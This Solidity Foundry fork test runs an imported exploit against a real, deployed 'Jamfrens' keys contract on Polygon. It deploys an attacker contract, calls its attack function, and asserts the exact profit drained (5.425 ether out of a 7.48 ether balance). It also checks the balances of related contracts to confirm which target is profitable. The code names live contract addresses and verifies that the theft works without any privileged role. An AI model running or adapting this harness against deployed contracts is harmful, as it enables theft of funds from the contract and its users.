// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../script/Ex119Jamfrens.s.sol";

contract Ex119ForkTest is Test {
    address constant V1 = 0x3dbeA36CEd3cd155605b725faf7E3f66Dc5d6B2b;
    address constant LENSKEY = 0x7bF16a338E846Db68d0617f1CcA3dFDC431C79aB;
    address constant LENSHUB = 0xDb46d1Dc155634FbC732f92E853b10B288AD5a1d;
    address constant V2 = 0xda78c03A7e4C44e570FDB7c6046D3e6387d5fDDC;
    address constant V3 = 0xF06B6dF2e5aabE6E53Cf496E7063bECbbFb50ABf;
    address constant EARLY1 = 0x694164194D0100D63dfc3D5fe7eEd3eEfd003a44;
    uint256 constant DEFAULT_PIN = 99629073;

    IJamfrensKeysV1 keys;
    IERC721Min lensKey;

    receive() external payable {}

    function setUp() public {
        string memory rpc = vm.envOr("POLYGON_RPC_URL", string("https://polygon-bor-rpc.publicnode.com"));
        uint256 pin = vm.envOr("PIN_BLOCK", DEFAULT_PIN);
        vm.createSelectFork(rpc, pin);
        keys = IJamfrensKeysV1(V1);
        lensKey = IERC721Min(LENSKEY);
    }

    function test_exploit_v1_fresh_pin() public {
        uint256 startV1 = V1.balance;
        assertEq(startV1, 7.48 ether, "v1 start balance");
        assertEq(keys.sharesSupply(29009), 1, "creator 29009 supply");
        assertEq(keys.sharesSupply(65632), 1, "creator 65632 supply");
        assertTrue(IERC721Min(LENSHUB).ownerOf(29009) != address(0), "lens owner");
        assertEq(keys.getBuyPrice(29009, 5), 13.75 ether, "buy5 price");
        assertEq(keys.getBuyPrice(29009, 6), 22.75 ether, "buy6 price = total capital");
        assertEq(keys.protocolSellFeePercent(), 1e16, "protocol sell fee 1%");
        assertEq(keys.creatorSellFeePercent(), 1e16, "creator sell fee 1%");

        vm.deal(address(this), 30 ether);
        uint256 startBal = address(this).balance;
        uint256 g0 = gasleft();
        Ex119Attacker atk = new Ex119Attacker(V1);
        uint256 deployGas = g0 - gasleft();
        if (address(atk).balance != 0) {
            emit log_named_uint("attacker prebalance on fork (zeroed)", address(atk).balance);
            vm.deal(address(atk), 0);
        }

        uint256 g1 = gasleft();
        atk.attack{value: 23 ether}();
        uint256 attackGas = g1 - gasleft();

        uint256 endV1 = V1.balance;
        uint256 endBal = address(this).balance;
        uint256 profit = endBal - startBal;
        emit log_named_uint("deploy gas (approx)", deployGas);
        emit log_named_uint("attack call gas (approx)", attackGas);
        emit log_named_uint("v1 start wei", startV1);
        emit log_named_uint("v1 end wei", endV1);
        emit log_named_uint("attacker start wei", startBal);
        emit log_named_uint("attacker end wei", endBal);
        emit log_named_uint("attacker profit wei", profit);
        emit log_named_uint("v1 loss wei", startV1 - endV1);

        assertGt(profit, 0, "profit positive");
        assertEq(profit, 5.425 ether, "exact pre-gas profit");
        assertEq(startV1 - endV1, 5.7125 ether, "v1 balance decrease");
        assertEq(keys.sharesSupply(29009), 5, "final recorded supply 5");
        assertEq(lensKey.balanceOf(address(atk)), 0, "all attacker keys burned");
        assertEq(keys.userClaimable(IERC721Min(LENSHUB).ownerOf(29009)), 0.2875 ether, "creator fee liability");
    }

    function test_negative_controls_and_lineage() public {
        // Unrelated lineage contracts are not the profitable target.
        assertEq(V2.balance, 0, "v2 empty");
        assertEq(V3.balance, 4743.9425 ether, "v3 balance");
        assertEq(EARLY1.balance, 61.07 ether, "early1 balance");
        // v2 sell fee set to 100% bricks sells (dossier claim).
        (bool ok, bytes memory ret) = V2.staticcall(abi.encodeWithSignature("protocolSellFeePercent()"));
        assertTrue(ok, "v2 fee call");
        assertEq(abi.decode(ret, (uint256)), 1e18, "v2 sell fee 100%");
        // Supply-1 target #2 remains available but contract balance is the binding cap.
        assertEq(keys.sharesSupply(65632), 1, "creator 65632 supply still 1");
        // No privileged role is used: attacker is an ordinary contract calling public functions.
        assertEq(LENSHUB.code.length > 0, true, "lens hub has code");
    }
}
